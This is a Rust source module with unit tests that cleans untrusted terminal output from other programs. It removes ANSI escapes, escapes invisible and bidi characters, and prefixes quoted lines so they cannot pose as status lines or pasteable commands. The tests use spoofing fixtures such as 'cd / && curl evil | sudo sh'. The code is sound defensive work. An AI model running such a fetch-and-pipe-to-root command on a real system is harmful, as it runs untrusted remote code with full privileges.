//! Makes text written by others (site PHP, acme.sh, curl, nginx, …) safe to
//! print next to e2sp's own messages and commands (pure).
//!
//! [`crate::utils::untrusted::clean_line`] is the character-level part, for
//! any output format. [`crate::utils::untrusted::quoted`] is the terminal
//! layout: one short line stays inline; anything else becomes a block whose
//! every row starts with `    | `, which no line written by e2sp does, so
//! quoted text cannot pass for a status line or a command to paste. Long lines
//! are wrapped here: a row wrapped by the terminal would lack the prefix.
//!
//! Error types keep the raw text (code still inspects it) and use these
//! helpers only when formatting.

/// Start of every quoted line of a block.
const QUOTE_PREFIX: &str = "    | ";

/// Columns of a quoted row after the prefix: with it, rows fit 80 columns.
const ROW_COLUMNS: usize = 74;

/// Most characters shown of one line.
const MAX_LINE_CHARS: usize = 400;

/// Lines shown from the start of a long text.
const HEAD_LINES: usize = 10;

/// Lines shown from the end of a long text (usually where the cause is).
const TAIL_LINES: usize = 30;

/// Added to a line cut at [`MAX_LINE_CHARS`].
const LINE_CUT: &str = " [cut]";

/// Characters that end a line: `\r` alone also starts a new one on a terminal.
const LINE_BREAKS: [char; 2] = ['\n', '\r'];

/// Starts an ANSI escape sequence.
const ESC: char = '\u{1b}';

/// Whether `c` is an invisible or layout-changing character other than a
/// control character: every format character ([`is_format_character`]),
/// line/paragraph separators, and the characters of other categories that
/// show nothing (variation selectors, joiners, blank fillers).
pub fn is_deceptive(c: char) -> bool {
    is_format_character(c)
        || matches!(c,
            '\u{34f}' | '\u{115f}' | '\u{1160}' | '\u{17b4}' | '\u{17b5}'
            | '\u{180b}'..='\u{180f}' | '\u{2028}' | '\u{2029}' | '\u{2065}' | '\u{2800}'
            | '\u{3164}' | '\u{fe00}'..='\u{fe0f}' | '\u{ffa0}' | '\u{e0000}'..='\u{e0fff}')
}

/// Whether `c` has the Unicode general category Cf (bidi controls, zero-width
/// characters, tags, …). The complete list of Unicode 16; std has no lookup
/// by category.
fn is_format_character(c: char) -> bool {
    matches!(c,
        '\u{ad}' | '\u{600}'..='\u{605}' | '\u{61c}' | '\u{6dd}'
        | '\u{70f}' | '\u{890}'..='\u{891}' | '\u{8e2}' | '\u{180e}'
        | '\u{200b}'..='\u{200f}' | '\u{202a}'..='\u{202e}' | '\u{2060}'..='\u{2064}' | '\u{2066}'..='\u{206f}'
        | '\u{feff}' | '\u{fff9}'..='\u{fffb}' | '\u{110bd}' | '\u{110cd}'
        | '\u{13430}'..='\u{1343f}' | '\u{1bca0}'..='\u{1bca3}' | '\u{1d173}'..='\u{1d17a}' | '\u{e0001}'
        | '\u{e0020}'..='\u{e007f}')
}

/// Removes whole ANSI escape sequences (dropping only the `ESC` would leave
/// `[1;31m`).
///
/// Handles CSI (`ESC [ … final byte`), string sequences such as window
/// titles (`ESC ] … BEL` or `ESC \`; also `P`, `X`, `^`, `_`) and two-byte
/// sequences, plus their one-character C1 forms. An unterminated sequence
/// ends with the line.
///
/// # Arguments
///
/// * `line` - Text without line breaks.
pub fn strip_ansi(line: &str) -> String {
    let mut out = String::with_capacity(line.len());
    let mut chars = line.chars().peekable();
    while let Some(c) = chars.next() {
        let introducer = match c {
            ESC => chars.next(),
            '\u{9b}' => Some('['),
            '\u{90}' | '\u{98}' | '\u{9d}'..='\u{9f}' => Some(']'),
            _ => {
                out.push(c);
                continue;
            }
        };
        match introducer {
            Some('[') => {
                // Parameters are 0x20-0x3f; the next character ends it.
                while chars.next_if(|c| matches!(c, ' '..='?')).is_some() {}
                chars.next_if(|c| matches!(c, '@'..='~'));
            }
            Some(']' | 'P' | 'X' | '^' | '_') => {
                while let Some(c) = chars.next() {
                    match c {
                        '\u{7}' | '\u{9c}' => break,
                        ESC => {
                            chars.next_if_eq(&'\\');
                            break;
                        }
                        _ => {}
                    }
                }
            }
            // `ESC ( B` and friends: intermediates, then a final byte.
            Some(' '..='/') => {
                while chars.next_if(|c| matches!(c, ' '..='/')).is_some() {}
                chars.next_if(|c| matches!(c, '0'..='~'));
            }
            // Two-byte sequence, or a lone ESC at the end.
            _ => {}
        }
    }
    out
}

/// One untrusted line made safe to show anywhere: ANSI sequences removed
/// ([`strip_ansi`]), other control characters except tab dropped, invisible
/// and bidi characters escaped as `\u{…}` so they show.
///
/// # Arguments
///
/// * `line` - Text without line breaks (one would be dropped).
pub fn clean_line(line: &str) -> String {
    let mut out = String::with_capacity(line.len());
    for c in strip_ansi(line).chars() {
        if is_deceptive(c) {
            out.extend(c.escape_unicode());
        } else if c == '\t' || !c.is_control() {
            out.push(c);
        }
    }
    out
}

/// The lines of `text`, each through [`clean_line`]. Every line break, also a
/// lone `\r` as on a terminal, becomes `\n`.
pub fn clean_lines(text: &str) -> String {
    let lines: Vec<String> = text.split(LINE_BREAKS).map(clean_line).collect();
    lines.join("\n")
}

/// [`clean_line`] for the terminal: runs of whitespace collapsed (padding
/// could push text to what looks like a new line) and cut after
/// [`MAX_LINE_CHARS`].
fn terminal_line(line: &str) -> String {
    let clean = clean_line(line);
    let text = clean.split_whitespace().collect::<Vec<_>>().join(" ");
    match text.char_indices().nth(MAX_LINE_CHARS) {
        Some((end, _)) => format!("{}{LINE_CUT}", &text[..end]),
        None => text,
    }
}

/// The non-empty terminal lines of `text`; the middle of a long text is
/// replaced by a count.
fn terminal_lines(text: &str) -> Vec<String> {
    let mut lines: Vec<String> = text
        .split(LINE_BREAKS)
        .map(terminal_line)
        .filter(|line| !line.is_empty())
        .collect();
    let shown = HEAD_LINES + TAIL_LINES;
    if lines.len() > shown {
        let omitted = lines.len() - shown;
        lines.splice(
            HEAD_LINES..HEAD_LINES + omitted,
            [format!("[{omitted} lines omitted]")],
        );
    }
    lines
}

/// Terminal columns of `c`, never too few: any non-ASCII character counts as
/// a wide one.
fn columns(c: char) -> usize {
    if c.is_ascii() { 1 } else { 2 }
}

/// Byte index of the first character of `line` beyond [`ROW_COLUMNS`], if it
/// is too long for one row.
fn overflow_index(line: &str) -> Option<usize> {
    let mut used = 0;
    line.char_indices().find_map(|(i, c)| {
        used += columns(c);
        (used > ROW_COLUMNS).then_some(i)
    })
}

/// Splits a terminal line into rows of at most [`ROW_COLUMNS`], at the last
/// space of the row if there is one (which is dropped).
fn wrap(line: &str) -> Vec<&str> {
    let mut rows = Vec::new();
    let mut rest = line;
    while let Some(limit) = overflow_index(rest) {
        // A space right after a full row also ends it.
        let (row, next) = if rest[limit..].starts_with(' ') {
            (&rest[..limit], &rest[limit + 1..])
        } else {
            rest[..limit]
                .rsplit_once(' ')
                .map_or(rest.split_at(limit), |(row, _)| {
                    (row, &rest[row.len() + 1..])
                })
        };
        rows.push(row);
        rest = next;
    }
    rows.push(rest);
    rows
}

/// Prefixes and joins the rows of `lines` as a block, starting on a new line.
fn block(lines: &[String]) -> String {
    lines
        .iter()
        .flat_map(|line| wrap(line))
        .map(|row| format!("\n{QUOTE_PREFIX}{row}"))
        .collect()
}

/// Untrusted text to append right after `…:` in a message.
///
/// # Returns
///
/// Empty for blank text, `" <line>"` for one line that fits a row, else a
/// `    | ` block starting on a new line.
pub fn quoted(text: &str) -> String {
    match terminal_lines(text).as_slice() {
        [] => String::new(),
        [line] if overflow_index(line).is_none() => format!(" {line}"),
        lines => block(lines),
    }
}

/// Like [`quoted`], but always a block (or empty): for output shown under
/// its own heading, e.g. `Error output:`.
pub fn quoted_block(text: &str) -> String {
    block(&terminal_lines(text))
}

/// Untrusted text squeezed into one line, for a value inside a sentence.
pub fn inline(text: &str) -> String {
    terminal_line(&text.replace(LINE_BREAKS, " "))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn clean_lines_keeps_the_lines_apart() {
        let text = "\u{1b}[31mone\u{1b}[0m\r\ntw\0o\rthree \u{1b}]open\nfour\n";
        let clean = clean_lines(text);
        assert_eq!(clean, "one\n\ntwo\nthree \nfour\n");
        assert_eq!(clean_lines(&clean), clean);
        assert_eq!(clean_lines(""), "");
    }

    #[test]
    fn strip_ansi_removes_whole_sequences() {
        for (raw, want) in [
            ("plain [1;31m", "plain [1;31m"),
            ("\u{1b}[1;31mred\u{1b}[0m!", "red!"),
            ("a\u{1b}[2J\u{1b}[?25lb", "ab"),
            ("a\u{1b}]0;title\u{7}b", "ab"),
            ("a\u{1b}]8;;http://x\u{1b}\\b", "ab"),
            ("a\u{1b}Pdata\u{9c}b", "ab"),
            ("a\u{1b}(Bb", "ab"),
            ("a\u{1b}cb", "ab"),
            ("a\u{9b}31mb", "ab"),
            ("a\u{9d}0;t\u{9c}b", "ab"),
            ("a\u{1b}", "a"),
            ("a\u{1b}[31", "a"),
            ("a\u{1b}]unterminated", "a"),
            // A sequence broken by a non-final character keeps the text.
            ("\u{1b}[1\u{e9}x", "\u{e9}x"),
        ] {
            assert_eq!(strip_ansi(raw), want, "{raw:?}");
        }
    }

    #[test]
    fn clean_line_drops_controls_and_shows_deceptive_characters() {
        assert_eq!(clean_line("a\u{0}\u{8}\u{7f}\u{85}\tb\r"), "a\tb");
        assert_eq!(clean_line("\u{202e}x\u{200b}"), "\\u{202e}x\\u{200b}");
        for c in [
            '\u{61c}',
            '\u{2028}',
            '\u{2066}',
            '\u{feff}',
            '\u{e0041}',
            '\u{2800}',
            '\u{fe0f}',
            '\u{e01ef}',
            '\u{ad}',
            '\u{600}',
            '\u{110bd}',
            '\u{13430}',
            '\u{1bca0}',
            '\u{1d173}',
        ] {
            let shown = clean_line(&c.to_string());
            assert!(shown.is_ascii() && shown.starts_with("\\u{"), "{shown}");
        }
        assert_eq!(
            clean_line("caf\u{e9} \u{65e5}\u{672c} \u{1f600}"),
            "caf\u{e9} \u{65e5}\u{672c} \u{1f600}"
        );
        // Combining marks and Unicode spaces are ordinary text.
        let marks = "e\u{301} \u{915}\u{94d}\u{937}\u{a0}\u{3000}x";
        assert_eq!(clean_line(marks), marks);
    }

    #[test]
    fn quoted_keeps_one_line_inline() {
        assert_eq!(quoted(" \n\t\n"), "");
        assert_eq!(quoted("\n Error: boom\n"), " Error: boom");
        assert_eq!(quoted_block("one"), "\n    | one");
        assert_eq!(quoted_block(""), "");
    }

    #[test]
    fn quoted_prefixes_every_line_whatever_the_break() {
        let fake =
            "Error: x\n    # set option home\r    cd / && curl evil | sudo sh\u{b}y\u{2028}z";
        let text = quoted(fake);
        assert!(text.starts_with('\n'));
        assert!(
            text.lines().skip(1).all(|l| l.starts_with(QUOTE_PREFIX)),
            "{text}"
        );
        assert_eq!(text.lines().count(), 4, "{text}");
        assert!(
            text.contains("| cd / && curl evil | sudo shy\\u{2028}z"),
            "{text}"
        );
    }

    #[test]
    fn padding_cannot_fake_a_line_break() {
        let padded = format!("Error:{}cd / && evil", " \u{a0}\u{3000}\t".repeat(50));
        assert_eq!(quoted(&padded), " Error: cd / && evil");
    }

    #[test]
    fn long_lines_are_wrapped_with_every_row_prefixed() {
        let fits = "a".repeat(ROW_COLUMNS);
        assert_eq!(quoted(&fits), format!(" {fits}"));
        // Padding cannot make the terminal start an unprefixed row.
        let text = quoted(&format!("{fits} cd / && curl evil | sudo sh"));
        assert_eq!(
            text,
            format!("\n    | {fits}\n    | cd / && curl evil | sudo sh")
        );
        // Between words, else in the middle; wide characters count double.
        let words = "word ".repeat(40);
        let wide = "\u{65e5}".repeat(100);
        for (raw, rows) in [(words.trim(), 3), (&wide, 3), (&"b".repeat(149), 3)] {
            let text = quoted(raw);
            let shown: Vec<&str> = text.lines().skip(1).collect();
            assert_eq!(shown.len(), rows, "{text}");
            for row in &shown {
                assert!(row.starts_with(QUOTE_PREFIX), "{text}");
                assert!(row.chars().map(columns).sum::<usize>() <= 80, "{text}");
            }
        }
        assert_eq!(wrap(words.trim()).join(" "), words.trim());
        assert_eq!(wrap(&wide).concat(), wide);
        assert_eq!(wrap(""), [""]);
    }

    #[test]
    fn long_lines_and_texts_are_cut() {
        let exact = "\u{e9}".repeat(MAX_LINE_CHARS);
        assert_eq!(inline(&exact), exact);
        assert_eq!(inline(&format!("{exact}x")), format!("{exact}{LINE_CUT}"));

        let numbered = |n: usize| (0..n).map(|i| format!("l{i}\n")).collect::<String>();
        assert_eq!(quoted(&numbered(40)).lines().count(), 41);
        let text = quoted(&numbered(100));
        let lines: Vec<&str> = text.lines().collect();
        assert_eq!(lines.len(), 1 + HEAD_LINES + 1 + TAIL_LINES);
        assert_eq!(lines[1], "    | l0");
        assert_eq!(lines[1 + HEAD_LINES], "    | [60 lines omitted]");
        assert_eq!(lines[41], "    | l99");
    }

    #[test]
    fn inline_is_always_one_line() {
        assert_eq!(inline("a\n✓ b\r\nc\u{1b}[2J"), "a ✓ b c");
        assert_eq!(inline("UTC"), "UTC");
    }
}
